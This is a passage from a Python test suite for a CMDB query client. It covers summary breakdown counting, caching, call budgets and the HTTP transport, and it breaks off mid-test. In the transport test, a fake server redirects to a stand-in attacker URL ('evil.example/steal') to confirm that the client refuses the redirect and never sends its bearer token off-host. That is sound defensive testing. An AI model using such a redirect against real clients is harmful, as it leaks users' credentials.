    out = run("Provider", recs, {"aws": 60, "azure": 40}, 100, 125, where=where)
    check("the where-only population is reported", out.get("whereTotal"), 125)
    check("records with no value are counted", out.get("recordsWithoutField"), 25)
    check("...and the note names the count", "25 of 125 records matching --where" in (out.get("note") or ""), True)
    check("...says they have no value and sit in no group",
          "no value for 'Provider' and are in no group" in (out.get("note") or ""), True)
    check("complete keeps its meaning: every record WITH the field is grouped", out.get("complete"), True)
    check("total stays the gated denominator", out.get("total"), 100)
    wq = where_only_calls("Provider")
    check("exactly one where-only count is made", len(wq), 1)
    check("...querying --where alone, no exists gate", wq[0].get("query") if wq else None,
          m.and_query(where))

    # --- no --where: the note says "records", not "matching --where" ----------------------------
    out = run("Provider", recs, {"aws": 60, "azure": 40}, 100, 125)
    check("without --where the gap is still stated", "25 of 125 records (" in (out.get("note") or ""), True)

    # --- every record has the field: zero gap, stated as zero, no note -----------------------
    out = run("Provider", recs, {"aws": 60, "azure": 40}, 100, 100, where=where)
    check("no gap -> recordsWithoutField is 0", out.get("recordsWithoutField"), 0)
    check("...with the population alongside", out.get("whereTotal"), 100)
    check("...and no note", "note" in out, False)

    # --- NO record has the field: an empty breakdown must not read as a zero population ---------
    out = run("Provider", [], {}, 0, 40, where=where)
    check("an all-empty field reports every match as without it", out.get("recordsWithoutField"), 40)
    check("...and names them", "40 of 40 records matching --where" in (out.get("note") or ""), True)

    # --- the count failed: unknown, never 0, and never cached -----------------------------------
    monkeypatch.delenv("MERIDIAN_NO_CACHE", raising=False)
    stamp = "2026-09-24T10:12:12Z"
    out = run("Provider", recs, {"aws": 60, "azure": 40}, 100, RuntimeError("HTTP 500: x"),
              where=where, rebuilt=stamp)
    check("a failed count is flagged", out.get("whereTotalUnavailable"), True)
    check("...and reports no gap figure at all", ("recordsWithoutField" in out, "whereTotal" in out),
          (False, False))
    check("...and says so", "could not be counted" in (out.get("note") or ""), True)
    check("...and is not cached", m.rescache_get("summary_by", m.RESCACHE_TTL, table="asset",
          by="Provider", where=sorted(where), rebuilt=stamp)[0], None)

    # A count below the gated total is two reads that disagree -- unknown, not negative.
    out = run("Provider", recs, {"aws": 60, "azure": 40}, 100, 90, where=where)
    check("an inconsistent count is unknown, not negative",
          (out.get("whereTotalUnavailable"), "recordsWithoutField" in out), (True, False))

    # --- the cached path carries the new keys -----------------------------------------------
    m.drop_rescache()
    fresh = run("Provider", recs, {"aws": 60, "azure": 40}, 100, 125, where=where, rebuilt=stamp)
    served = run("Provider", recs, {"aws": 60, "azure": 40}, 100, 125, where=where, rebuilt=stamp)
    check("a repeat is served from cache", (served.get("fromCache"), len(state["calls"])), (True, 0))
    check("...carrying recordsWithoutField", served.get("recordsWithoutField"), 25)
    check("...and whereTotal", served.get("whereTotal"), fresh.get("whereTotal"))
    check("...and the note", served.get("note"), fresh.get("note"))

    # An entry cached before the where-only count existed has none of its keys. Served, the
    # gap would be silently absent -- so it is a miss and the count is made.
    m.drop_rescache()
    legacy = {k: v for k, v in fresh.items()
              if k not in ("whereTotal", "recordsWithoutField", "fromCache", "cacheAgeSeconds")}
    m.rescache_put("summary_by", legacy, table="asset", by="Provider", where=sorted(where),
                   rebuilt=stamp)
    again = run("Provider", recs, {"aws": 60, "azure": 40}, 100, 125, where=where, rebuilt=stamp)
    check("a pre-gap cache entry is a miss, not a silent answer",
          (again.get("fromCache"), again.get("recordsWithoutField")), (None, 25))
    m.drop_rescache()

    # --- it survives into a snapshot and onto the digest ----------------------------------------
    out = run("Provider", recs, {"aws": 60, "azure": 40}, 100, 125, where=where)
    snap = m._snapshot_breakdown(out)
    check("a snapshot breakdown keeps recordsWithoutField", snap.get("recordsWithoutField"), 25)
    check("...and whereTotal", snap.get("whereTotal"), 125)
    _, _, body = m._digest_html({"breakdown": out})
    check("the digest labels the gap", "25 records have no value and are not shown" in body, True)
    _, _, body = m._digest_html({"breakdown": run("Provider", recs, {"aws": 60, "azure": 40},
                                                  100, 100, where=where)})
    check("...and says nothing when there is none", "have no value" in body, False)
    _, _, body = m._digest_html({"breakdown": run("Provider", recs, {"aws": 60, "azure": 40},
                                                  100, RuntimeError("HTTP 500: x"), where=where)})
    check("...and says so when the count failed", "could not be counted" in body, True)

    # --- a List field with full coverage: the coverage note must not claim "every record" ------
    out = run("Provider", recs, {"aws": 60, "azure": 40}, 100, 125, where=where, dtype="List")
    note = out.get("note") or ""
    check("List + gap: the note states the gap", "25 of 125 records matching --where" in note, True)
    check("...and does not contradict it with 'every record'", "Every record falls" in note, False)
    check("...scoping coverage to records with a value",
          "Every record with a value for 'Provider' falls in at least one group" in note, True)

    # --- the nested path has no gate, so it is unchanged: no extra call, no new keys -------------
    nrecs = [{"Details": [{"OS": "Linux"}]}] * 60 + [{"Details": [{"OS": "Windows"}]}] * 40
    out = run("Details.OS", nrecs, {"Linux": 600, "Windows": 400}, 1000, 1500, where=where)
    # One where-shaped count is made, and it is the total itself (the nested query has no gate to
    # count without). A second one would be the gap count this path must not make.
    check("nested: the only where-shaped count is the total", len(where_only_calls("Details.OS")), 1)
    check("nested: ...and the total is what it returned", out.get("total"), 1000)
    check("nested: no gap keys", [k for k in ("whereTotal", "recordsWithoutField",
                                              "whereTotalUnavailable") if k in out], [])
    check("nested: completeness unchanged", (out.get("coveredRecords"), out.get("complete")), (1000, True))


def test_summary_numeric_values(m, monkeypatch, tmp_path):
    """`summary --by` on an Integer or Float field must query each value as a JSON number.

    Values are grouped by their string form, and they used to be sent back that way. A quoted number
    is answered with 0 records and no error, so `--by` on an Integer SmartLabel reported every group
    as 0 (measured live: 19 values, all 0, over every user on the stack). The fake API here answers the way the
    real one does: a count only for an unquoted value."""
    import tempfile
    sent = []

    def fake_call(method, endpoint, body=None, retries=1):
        body = body or {}
        paging, groups = body.get("paging", {}), body.get("query") or []
        if paging.get("recordsPerPage") == 1:
            clauses = [c for g in groups for c in g if c.get("searchFieldName") == "Rank"]
            if not clauses:
                return {"totalRecords": 100, "data": []}                  # the where-only count
            if any(c.get("operator") == "exists" for c in clauses):
                return {"totalRecords": 100, "data": []}                  # the gated total
            sent.extend(c["value"] for c in clauses)
            if len(groups[-1]) > 1:                                        # List coverage probe
                return {"totalRecords": 100, "data": []}
            v = clauses[0]["value"]
            real = {11: 60, 12.5: 40}
            return {"totalRecords": real.get(v, 0) if not isinstance(v, str) else 0, "data": []}
        return {"totalRecords": 100, "data": [{"Rank": 11}] * 60 + [{"Rank": 12.5}] * 40}

    monkeypatch.setattr(m, "call", fake_call)
    monkeypatch.setattr(m, "check_fields", lambda *a, **k: None)
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    monkeypatch.setattr(m, "CFG_DIR", tempfile.mkdtemp(prefix="num-", dir=tmp_path))
    for dtype in ("Integer", "Float"):
        sent.clear()
        monkeypatch.setattr(m, "field_type", lambda t, f, d=dtype: d)
        out = m.summarize_by("user", "Rank")
        check("%s: every value is queried as a number" % dtype,
              all(not isinstance(v, str) for v in sent) and bool(sent), True)
        check("%s: so each group gets its real count" % dtype,
              sorted((g["value"], g["count"]) for g in out["groups"]), [("11", 60), ("12.5", 40)])
        check("%s: and the breakdown is complete" % dtype, out.get("complete"), True)
    # String fields are unchanged: the value stays a string.
    sent.clear()
    monkeypatch.setattr(m, "field_type", lambda t, f: "String")
    m.summarize_by("user", "Rank")
    check("String: values are still sent as strings", all(isinstance(v, str) for v in sent), True)


def test_summary_one_wave(m, monkeypatch, tmp_path):
    """The sample path of `summary --by` learns its total from a count, then reads its whole sample
    as one wave. It is the path a dotted field takes and the fallback for the remainder rounds.

    Page 0 used to be read first and alone, because its totalRecords decides which pages exist. Where
    a page takes over ten seconds, that was a third of the breakdown spent learning one integer before
    the other seven pages could start. These checks hold the order (count, then pages), the shape (one
    batch with page 0 inside it), and that the sample itself is the one the old order read."""
    import tempfile
    state = {"total": 0, "fail": set(), "events": [], "batches": []}
    real_parallel = m.parallel

    def fake_call(method, endpoint, body=None, retries=1):
        body = body or {}
        paging, groups = body.get("paging", {}), body.get("query") or []
        if paging.get("recordsPerPage") == 1:
            clauses = [c for g in groups for c in g if c.get("searchFieldName") == "Tier"]
            if not clauses or clauses[0].get("operator") == "exists":
                state["events"].append("total")                 # the gated total, or the where-only count
                return {"totalRecords": state["total"], "data": []}
            return {"totalRecords": state["total"] // 2, "data": []}    # one value's exact count
        page = paging["page"]
        state["events"].append(("page", page, paging.get("recordsPerPage")))
        if page in state["fail"]:
            raise RuntimeError("HTTP 500: page %d" % page)
        left = max(0, min(100, state["total"] - 100 * page))
        return {"totalRecords": state["total"], "data": [{"Tier": "t%d" % (page % 2)}] * left}

    def spy_parallel(tasks):
        state["batches"].append(len(tasks))
        return real_parallel(tasks)

    def run(total, fail=()):
        state.update(total=total, fail=set(fail), events=[], batches=[])
        return m.summarize_by("asset", "Tier")

    def pages():
        return [e[1] for e in state["events"] if e != "total"]

    monkeypatch.setattr(m, "call", fake_call)
    _sample_only(m, monkeypatch)
    monkeypatch.setattr(m, "parallel", spy_parallel)
    monkeypatch.setattr(m, "check_fields", lambda *a, **k: None)
    monkeypatch.setattr(m, "field_type", lambda t, f: "String")
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    monkeypatch.setattr(m, "CFG_DIR", tempfile.mkdtemp(prefix="wave-", dir=tmp_path))

    # --- a result set far larger than the sample -------------------------------------------------
    out = run(40000)
    check("the total is known before any page is read", state["events"][:2], ["total", "total"])
    check("...and no count is repeated among the pages",
          [e for e in state["events"][2:] if e == "total"], [])
    check("the whole sample goes out as one batch, after the two counts", state["batches"][:2],
          [2, m.SUMMARY_SAMPLE_PAGES])
    # The pages the old order read: page 0 first, then the rest spread across the result set.
    last = (40000 + 99) // 100 - 1
    step = last / float(m.SUMMARY_SAMPLE_PAGES - 1)
    old_picks = sorted({0} | {int(round(i * step)) for i in range(1, m.SUMMARY_SAMPLE_PAGES)})
    check("the sample is the same pages as before", sorted(pages()), old_picks)
    check("...page 0 among them, read once", pages().count(0), 1)
    check("...each a full page", {e[2] for e in state["events"] if e != "total"}, {100})
    check("...so the same number of records is sampled", out.get("sampledForValues"),
          100 * m.SUMMARY_SAMPLE_PAGES)
    check("the count is the denominator", out.get("total"), 40000)
    check("both values are found and the breakdown is complete",
          (sorted(g["value"] for g in out["groups"]), out.get("complete")), (["t0", "t1"], True))

    # --- fewer records than one page: one page, nothing else -------------------------------------
    out = run(60)
    check("a small result reads page 0 only", pages(), [0])
    check("...and samples every record", out.get("sampledForValues"), 60)

    # --- no records: the count already said so, and no page is requested -------------------------
    out = run(0)
    check("an empty result reads no page at all", pages(), [])
    check("...and reports an empty breakdown, not a failure",
          (out.get("total"), out.get("sampledForValues"), out.get("groups")), (0, 0, []))

    # --- one page lost: a smaller sample, which the breakdown states -----------------------------
    out = run(40000, fail={old_picks[3]})
    check("a lost page shrinks the sample rather than failing the breakdown",
          out.get("sampledForValues"), 100 * (m.SUMMARY_SAMPLE_PAGES - 1))
    out = run(40000, fail={0})
    check("...page 0 included: it is a sample page now, not the source of the total",
          (out.get("sampledForValues"), out.get("total")), (100 * (m.SUMMARY_SAMPLE_PAGES - 1), 40000))

    # --- every page lost: that is a failed read, never an empty breakdown ------------------------
    try:
        run(40000, fail=set(old_picks))
        check("a sample with no pages raises", False, True)
    except RuntimeError as e:
        check("a sample with no pages raises the page's own error", "HTTP 500" in str(e), True)


def test_summary_remainder(m, monkeypatch, tmp_path):
    """`summary --by` finds values in rounds: after a small first sample, each round reads only records
    holding NONE of the values counted so far, so it sees exactly what the last one missed.

    A sample finds the common values and misses the rare ones, and a breakdown that missed one used
    to say so and stop. Run against _FakeCmdb, which answers queries the way the API does, so these
    hold the property that matters (a rare value is found, counted and the breakdown is complete)
    and the two that keep it safe: a round only proposes values, so an API that ignores negation
    costs a wasted round and never a wrong count; and the rounds never spend more calls than the
    sample method did at its worst."""
    import tempfile
    ROUND, PAGE = m.SUMMARY_ROUND_RECORDS, 100
    monkeypatch.setattr(m, "check_fields", lambda *a, **k: None)
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    monkeypatch.setattr(m, "CFG_DIR", tempfile.mkdtemp(prefix="rem-", dir=tmp_path))

    def run(records, by, dtype="String", where=None, **fake_kw):
        api = _FakeCmdb(records, **fake_kw)
        monkeypatch.setattr(m, "call", api.call)
        monkeypatch.setattr(m, "field_type", lambda t, f: dtype)
        return api, m.summarize_by("asset", by, where)

    def groups(out):
        return {g["value"]: g["count"] for g in out["groups"]}

    def truth(records, by, where=lambda r: True):
        """Exact count of every value, straight from the records."""
        t = {}
        for r in records:
            v = r.get(by)
            for x in (v if isinstance(v, list) else [v]):
                if x is not None and where(r):
                    t[str(x)] = t.get(str(x), 0) + 1
        return t

    # --- a rare value the first round cannot see -------------------------------------------------
    # 10 "crit" records sit inside the first 2,000, between the places a first round reads.
    tiers = ([{"Tier": "low"}] * 100 + [{"Tier": "crit"}] * 10 + [{"Tier": "low"}] * 1900
             + [{"Tier": "med"}] * 990)
    api, out = run(tiers, "Tier")
    check("the rare value is found and counted exactly", groups(out), {"low": 2000, "med": 990, "crit": 10})
    check("...so the breakdown is complete", (out.get("complete"), out.get("accountedRecords")), (True, 3000))
    check("...with no gap note", "note" in out, False)
    check("...in two rounds", out.get("discoveryRounds"), 2)
    first, second = api.pages(ROUND)[:-1], api.pages(ROUND)[-1]
    check("the first round asks for no negation", [_FakeCmdb.negated(b, "Tier") for b in first],
          [[]] * m.SUMMARY_SAMPLE_PAGES)
    check("the second asks for records holding neither value found", _FakeCmdb.negated(second, "Tier"),
          ["low", "med"])
    check("...still gated on the field having a value",
          any(c["operator"] == "exists" for g in second["query"] for c in g), True)
    check("...and reads one small page, because ten records are left", len(api.pages(ROUND)),
          m.SUMMARY_SAMPLE_PAGES + 1)
    check("no 100-record page is read at all", api.pages(PAGE), [])
    check("the records read are counted", out.get("sampledForValues"), ROUND * m.SUMMARY_SAMPLE_PAGES + 10)
    check("apiCalls is the number of calls made", out.get("apiCalls"), len(api.calls))
    # The same records through the sample path: the fixture is one a sample genuinely misses.
    with monkeypatch.context() as mp:
        _sample_only(m, mp)
        _, sampled = run(tiers, "Tier")
    check("the sample method misses that value on the same records",
          (sampled.get("complete"), sampled.get("unaccountedRecords"), "crit" in groups(sampled)),
          (False, 10, False))

    # --- every value in the first round: one round, and nothing is asked twice --------------------
    api, out = run([{"Tier": "low"}] * 600 + [{"Tier": "med"}] * 400, "Tier")
    check("a field the first round covers is done in one", (out.get("discoveryRounds"), out.get("complete")),
          (1, True))
    check("...for two counts, the pages and one count per value", len(api.calls),
          2 + m.SUMMARY_SAMPLE_PAGES + 2)
    check("...with no negated query", [b for b in api.calls if _FakeCmdb.negated(b, "Tier")], [])

    # --- --where travels with every round, and the no-value gap is still reported -----------------
    scoped = ([dict(r, Site="east") for r in tiers] + [{"Site": "east"}] * 50
              + [{"Tier": "other", "Site": "west"}] * 500)
    where = ["Site == String east"]
    api, out = run(scoped, "Tier", where=where)
    check("--where scopes the rounds: another site's value is never a group", groups(out),
          {"low": 2000, "med": 990, "crit": 10})
    check("...on every call", [b for b in api.calls if not any(
        c["searchFieldName"] == "Site" and c["value"] == "east" for g in b["query"] for c in g)], [])
    check("...and records with no value are still counted apart",
          (out.get("total"), out.get("whereTotal"), out.get("recordsWithoutField"), out.get("complete")),
          (3000, 3050, 50, True))

    # --- a List field: `not match`, and coverage measured each round, never twice -----------------
    srcs = ([{"Src": ["aws", "okta"]}] * 100 + [{"Src": ["zebra"]}] * 20 + [{"Src": ["aws", "okta"]}] * 900
            + [{"Src": ["okta"]}] * 500)
    api, out = run(srcs, "Src", dtype="List")
    check("List: the rare value is found", groups(out), {"aws": 1000, "okta": 1500, "zebra": 20})
    check("List: coverage is complete", (out.get("coveredRecords"), out.get("complete")), (1520, True))
    check("List: the overlap is still explained",
          "one record can hold several values" in (out.get("note") or ""), True)
    check("List: the remainder is asked for with `not match`",
          sorted({c["operator"] for b in api.calls for g in b["query"] for c in g
                  if _FakeCmdb.negated(b, "Src")} - {"exists"}), ["not match"])
    or_counts = [b for b in api.calls if any(len(g) > 1 for g in b["query"])]
    check("List: one coverage count per round, and no second one at the end",
          (len(or_counts), out.get("discoveryRounds")), (2, 2))
    check("List: apiCalls is the number of calls made", out.get("apiCalls"), len(api.calls))

    # --- numbers are sent as numbers in the negation too ------------------------------------------
    ranks = [{"Rank": 1}] * 100 + [{"Rank": 3}] * 10 + [{"Rank": 1}] * 500 + [{"Rank": 2.5}] * 300
    for dtype in ("Integer", "Float"):
        api, out = run(ranks, "Rank", dtype=dtype)
        sent = [c["value"] for b in api.calls for g in b["query"] for c in g
                if c["searchFieldName"] == "Rank" and c["operator"] != "exists"]
        check("%s: no value is sent as a string, in `==` or `!=`" % dtype,
              [v for v in sent if isinstance(v, str)], [])
        check("%s: so the rare number is found" % dtype, (groups(out), out.get("complete")),
              ({"1": 600, "2.5": 300, "3": 10}, True))

    # --- an API that ignores negation costs a round, never a wrong answer -------------------------
    api, out = run(tiers, "Tier", ignore_negation=True)
    check("ignored negation: every count shown is still exact", groups(out), {"low": 2000, "med": 990})
    check("...the gap is stated exactly, not hidden",
          (out.get("complete"), out.get("unaccountedRecords")), (False, 10))
    check("...and the sample is read, so the answer is never worse than it was",
          len(api.pages(PAGE)), m.SUMMARY_SAMPLE_PAGES)
    check("...with what it cost still counted", out.get("apiCalls"), len(api.calls))

    # --- more values than can be counted: the cap, at the old method's worst-case cost ------------
    wide = [{"Tag": "t%02d" % (i % 60)} for i in range(3000)]
    api, out = run(wide, "Tag")
    real = truth(wide, "Tag")
    check("high cardinality: the cap is the number of groups", (len(out["groups"]), out.get("groupsCapped")),
          (m.SUMMARY_MAX_GROUPS, m.SUMMARY_MAX_GROUPS))
    check("...every count shown is exact", [v for v, c in groups(out).items() if real[v] != c], [])
    check("...it is never called complete", out.get("complete"), False)
    check("...what is left out is exact", out.get("unaccountedRecords"),
          sum(c for v, c in real.items() if v not in groups(out)))
    check("...more values were seen than counted", out.get("distinctValuesSeen") > m.SUMMARY_MAX_GROUPS, True)
    check("...for exactly the sample method's worst case", len(api.calls), m.SUMMARY_CALL_BUDGET)
    # The group cap is its own rule: today the call budget implies it, and a raised budget must not lift it.
    with monkeypatch.context() as mp:
        mp.setattr(m, "SUMMARY_CALL_BUDGET", 500)
        _, roomy = run(wide, "Tag")
    check("...and a larger call budget still counts no more than the cap", len(roomy["groups"]),
          m.SUMMARY_MAX_GROUPS)

    # --- a long tail: rounds stop at the call budget, and say exactly what is left ----------------
    tail = []
    for i in range(10):
        tail += [{"Tag": "big%02d" % i}] * 250
    for i in range(70):
        tail += [{"Tag": "small%02d" % i}] * 6
    api, out = run(tail, "Tag")
    real = truth(tail, "Tag")
    check("long tail: more than one round ran", out.get("discoveryRounds") > 1, True)
    check("...within the call budget", len(api.calls) <= m.SUMMARY_CALL_BUDGET, True)
    # Every record of a remainder holds a value not yet counted, so a page past the counts left to
    # spend is a wasted call. Per round: the pages read never outnumber the values then counted.
    spent, shape = [], []
    for b in api.calls[2:]:
        kind = "page" if b["paging"]["recordsPerPage"] == ROUND else "count"
        if kind == "page" and (not spent or spent[-1] == "count"):
            shape.append([0, 0])
        if kind == "page" or any(len(g) == 1 and g[0].get("operator") == "==" for g in b["query"]):
            shape[-1][0 if kind == "page" else 1] += 1
        spent.append(kind)
    check("...no round reads more pages than it goes on to count values",
          [s for s in shape if s[0] > s[1]], [])
    check("...apiCalls says what was spent", out.get("apiCalls"), len(api.calls))
    check("...every count shown is exact", [v for v, c in groups(out).items() if real[v] != c], [])
    check("...every large group is there", [v for v in real if v.startswith("big") and v not in groups(out)], [])
    check("...and what is left out is exact, never called complete",
          (out.get("complete"), out.get("unaccountedRecords")),
          (False, sum(c for v, c in real.items() if v not in groups(out))))
    check("...with no fallback to the sample: the rounds worked, the budget ran out",
          api.pages(PAGE), [])
    # Values the last round saw and could not afford to count are flagged like any other cap, so
    # the answer reads as partial for the right reason.
    check("...values seen and left uncounted are flagged as a cap",
          (out.get("distinctValuesSeen") > len(out["groups"]), out.get("groupsCapped")),
          (True, len(out["groups"])))

    # --- inside a digest the rounds after the first get a smaller allowance -----------------------
    # A digest's other sections need the rest of the 60 calls a minute, so its breakdown may not
    # spend what a lone `summary` may. The first round is not held to it: that costs what the sample
    # method did, value for value.
    full_groups = len(out["groups"])
    api = _FakeCmdb(tail)
    monkeypatch.setattr(m, "call", api.call)
    monkeypatch.setattr(m, "field_type", lambda t, f: "String")
    out = m.summarize_by("asset", "Tag", call_budget=m.SUMMARY_DIGEST_CALL_BUDGET)
    check("digest allowance: the breakdown stays inside it",
          len(api.calls) <= m.SUMMARY_DIGEST_CALL_BUDGET, True)
    check("...it is the later rounds that give way", 0 < len(out["groups"]) < full_groups, True)
    check("...every count shown is still exact", [v for v, c in groups(out).items() if real[v] != c], [])
    check("...and what is left out is still exact", out.get("unaccountedRecords"),
          sum(c for v, c in real.items() if v not in groups(out)))
    api = _FakeCmdb(wide)
    monkeypatch.setattr(m, "call", api.call)
    out = m.summarize_by("asset", "Tag", call_budget=m.SUMMARY_DIGEST_CALL_BUDGET)
    check("...the first round is not held to it: a wide field still gets the full cap",
          len(out["groups"]), m.SUMMARY_MAX_GROUPS)
    # A breakdown cut short under the smaller allowance is not what `summary` would return, so it
    # must not sit in the cache for `summary` to be served. A complete one is the same either way.
    monkeypatch.delenv("MERIDIAN_NO_CACHE", raising=False)
    stamp = "2026-09-24T10:12:12Z"

    def cached(by):
        return m.rescache_get("summary_by", m.RESCACHE_TTL, table="asset", by=by, where=[],
                              rebuilt=stamp)[0] is not None
    m.drop_rescache()
    monkeypatch.setattr(m, "call", _FakeCmdb(tail).call)
    m.summarize_by("asset", "Tag", call_budget=m.SUMMARY_DIGEST_CALL_BUDGET, rebuilt=stamp)
    check("a breakdown cut short under the digest allowance is not cached", cached("Tag"), False)
    m.summarize_by("asset", "Tag", refresh=True, rebuilt=stamp)
    check("...the same breakdown under the full allowance is", cached("Tag"), True)
    monkeypatch.setattr(m, "call", _FakeCmdb(tiers).call)
    m.summarize_by("asset", "Tier", call_budget=m.SUMMARY_DIGEST_CALL_BUDGET, rebuilt=stamp)
    check("...and a complete one is cached whatever its allowance", cached("Tier"), True)
    m.drop_rescache()
    passed = {}
    with monkeypatch.context() as mp:
        mp.setattr(m, "summarize_by", lambda *a_, **k: passed.update(k) or {"groups": []})
        mp.setattr(m, "stack_metrics", lambda: {"metrics": {}})
        mp.setattr(m, "summarize_connectors", lambda *a_, **k: {"summary": {}})
        mp.setattr(m, "top_n", lambda *a_, **k: {"top": []})
        mp.setattr(m, "ldg_rebuild", lambda: {})
        m.build_digest("asset")
    check("a digest gives its breakdown the smaller allowance", passed.get("call_budget"),
          m.SUMMARY_DIGEST_CALL_BUDGET)

    # --- the round limit: stop, and state the remainder -------------------------------------------
    blocks = []
    for i in range(6):
        blocks += [{"Tag": "b%d" % i}] * 100
    with monkeypatch.context() as mp:
        mp.setattr(m, "SUMMARY_SAMPLE_PAGES", 1)        # one page a round: each round finds one block
        api, out = run(blocks, "Tag")
    check("round limit: it stops after SUMMARY_ROUNDS", out.get("discoveryRounds"), m.SUMMARY_ROUNDS)
    check("...with the values found counted exactly", groups(out),
          {"b%d" % i: 100 for i in range(m.SUMMARY_ROUNDS)})
    check("...and the rest stated", (out.get("complete"), out.get("unaccountedRecords")),
          (False, 100 * (6 - m.SUMMARY_ROUNDS)))

    # --- a failed count: named, never complete, and no further round is built on it ---------------
    api = _FakeCmdb(tiers)
    api.fail = lambda b: any(c.get("operator") == "==" and c.get("value") == "med"
                             for g in b["query"] for c in g)
    monkeypatch.setattr(m, "call", api.call)
    monkeypatch.setattr(m, "field_type", lambda t, f: "String")
    out = m.summarize_by("asset", "Tier")
    check("a failed count is named", out.get("countsUnavailable"), ["med"])
    check("...the breakdown is not complete", out.get("complete"), False)
    check("...the count that worked is kept", groups(out), {"low": 2000})
    check("...and no remainder is asked for from an unknown", [b for b in api.calls
                                                               if _FakeCmdb.negated(b, "Tier")], [])

    # --- nothing to read, and a result smaller than one round -------------------------------------
    api, out = run([], "Tier")
    check("an empty result reads no page", (len(api.calls), out.get("groups"), out.get("discoveryRounds")),
          (2, [], 0))
    api, out = run([{"Tier": "low"}] * 20 + [{"Tier": "med"}] * 10, "Tier")
    check("a small result is read whole and is complete", (groups(out), out.get("complete")),
          ({"low": 20, "med": 10}, True))

    # --- a dotted field has no gate to take a remainder of: it reads the sample -------------------
    api, out = run([{"Details": [{"OS": "Linux"}]}] * 60 + [{"Details": [{"OS": "Windows"}]}] * 40,
                   "Details.OS")
    check("nested: no round is run", ("discoveryRounds" in out, len(api.pages(ROUND))), (False, 0))
    check("nested: the sample page is read", len(api.pages(PAGE)), 1)

    # --- the snapshot warning quotes the measured cost --------------------------------------------
    w = m._breakdown_cost_warnings([{"by": "Tag", "distinctValuesSeen": 20, "apiCalls": 37}])
    check("a snapshot warns with what the breakdown counted itself spending", w[0]["estimatedCalls"], 37)
    w = m._breakdown_cost_warnings([{"by": "Tag", "distinctValuesSeen": 20}])
    check("...and a record from before that key gets the sample method's arithmetic",
          w[0]["estimatedCalls"], 2 + m.SUMMARY_SAMPLE_PAGES + 20)
    check("the snapshot record keeps the measured cost", m._snapshot_breakdown(out).get("apiCalls"),
          out.get("apiCalls"))


def test_transport(m, monkeypatch):
    """call() speaks http.client over a pooled connection now. Two properties are worth pinning: a
    redirect must never carry the Authorization header to another host, and the pool must never hand
    back a socket opened for a different stack or a different TLS posture."""
    monkeypatch.setattr(m, "load_config", lambda: ("stack.example", "tok", None))
    monkeypatch.setattr(m, "pace", lambda: None)
    monkeypatch.setattr(m, "_ssl_context", lambda: None)
    # Off-host redirect: must be refused, and the second request must never be issued.
    seen = []

    def off_host(fqdn, key, ctx, method, endpoint, data, headers):
        seen.append(endpoint)
        return 302, "", "https://evil.example/steal", None

    monkeypatch.setattr(m, "_round_trip", off_host)
    try:
        m.call("GET", "/CMDB/v2/x", retries=0)
        check("off-host redirect raises", False, True)
    except RuntimeError as e:
        check("off-host redirect refused", "another host" in str(e), True)
        check("...and names the host", "evil.example" in str(e), True)
    check("token never replayed off-host", [p for p in seen if "steal" in p], [])

    # Same-host redirect: followed, because urlopen used to do it transparently.
    hops = []

    def same_host(fqdn, key, ctx, method, endpoint, data, headers):
        hops.append(endpoint)
        if endpoint == "/CMDB/v2/x":
            return 301, "", "/CMDB/v2/y", None
        return 200, '{"ok": true}', None, None

    monkeypatch.setattr(m, "_round_trip", same_host)
    check("same-host redirect followed", m.call("GET", "/CMDB/v2/x", retries=0), {"ok": True})
    check("...to the redirected path", hops, ["/CMDB/v2/x", "/CMDB/v2/y"])

    # A non-2xx keeps the string shape classify_connect_error() parses.
    monkeypatch.setattr(m, "_round_trip", lambda *a, **k: (403, '{"code":403001}', None, None))
    try:
        m.call("GET", "/CMDB/v2/x", retries=0)
        check("403 raises", False, True)
    except RuntimeError as e:
        check("403 error text still parses as HTTP 403", m.classify_connect_error(str(e)),
              ("forbidden", 403))

    # Pool must key on (fqdn, posture), not hand back any idle socket it happens to hold.
    m._POOL.clear()

    class Dummy:
        closed = False

        def close(self):
            self.closed = True

    d = Dummy()
    m._pool_put(("a.example", False), d)
    got = m._pool_get(("b.example", False), "b.example", None)
    check("pool won't reuse another stack's connection", got is d, False)
    check("...and closes the one it discarded", d.closed, True)
    m._POOL.clear()
    d2 = Dummy()
    m._pool_put(("a.example", False), d2)
    check("pool reuses a matching connection", m._pool_get(("a.example", False), "a.example", None) is d2, True)
    m._POOL.clear()
    d3 = Dummy()
    m._pool_put(("a.example", False), d3)
    check("pool won't reuse across a TLS-posture change",
          m._pool_get(("a.example", True), "a.example", None) is d3, False)
    m._POOL.clear()


def test_transport_gzip(m, monkeypatch):
    """Responses are requested gzipped and decoded only when the server says it encoded them. Driven
    through the real _round_trip with a fake connection, so the header, the Content-Encoding check
    and the decode are exercised together rather than each against a stub of the others."""
    import gzip
    monkeypatch.setattr(m, "load_config", lambda: ("stack.example", "tok", None))
    monkeypatch.setattr(m, "pace", lambda: None)
    monkeypatch.setattr(m, "_ssl_context", lambda: None)
    monkeypatch.setattr(m.time, "sleep", lambda s: None)
    sent = []

    class Resp:
        def __init__(self, body, enc):
            self.status, self._body, self._enc = 200, body, enc

        def read(self):
            return self._body

        def getheader(self, name):
            return self._enc if name == "Content-Encoding" else None

    def serve(body, enc):
        class Conn:
            def request(self, method, endpoint, body=None, headers=None):
                sent.append(dict(headers))

            def getresponse(self):
                return Resp(body, enc)

            def close(self):
                pass
        monkeypatch.setattr(m, "_pool_get", lambda *a: Conn())
        monkeypatch.setattr(m, "_pool_put", lambda *a: None)

    page = json.dumps({"totalRecords": 2, "data": [{"Asset_Name": "a"}, {"Asset_Name": "b"}]})
    serve(gzip.compress(page.encode()), "gzip")
    check("a gzipped page decodes to the same JSON", m.call("POST", "/CMDB/v2/data/cmdb", {}),
          json.loads(page))
    check("...and gzip was asked for", sent[-1].get("Accept-Encoding"), "gzip")
    check("...alongside the token, which still goes", sent[-1].get("Authorization"), "Bearer tok")

    # A stack or proxy that ignores the header sends plain JSON: it must pass through untouched.
    serve(page.encode(), None)
    check("a plain response is unaffected", m.call("POST", "/CMDB/v2/data/cmdb", {}), json.loads(page))
    # The header value is case-insensitive and may carry whitespace.
    serve(gzip.compress(page.encode()), " GZIP ")
    check("Content-Encoding is matched case-insensitively", m.call("GET", "/CMDB/v2/x"),
          json.loads(page))
    # RFC 1952 allows several members back to back; a decoder that stops after one returns half a page.
    half = len(page) // 2
    serve(gzip.compress(page[:half].encode()) + gzip.compress(page[half:].encode()), "gzip")
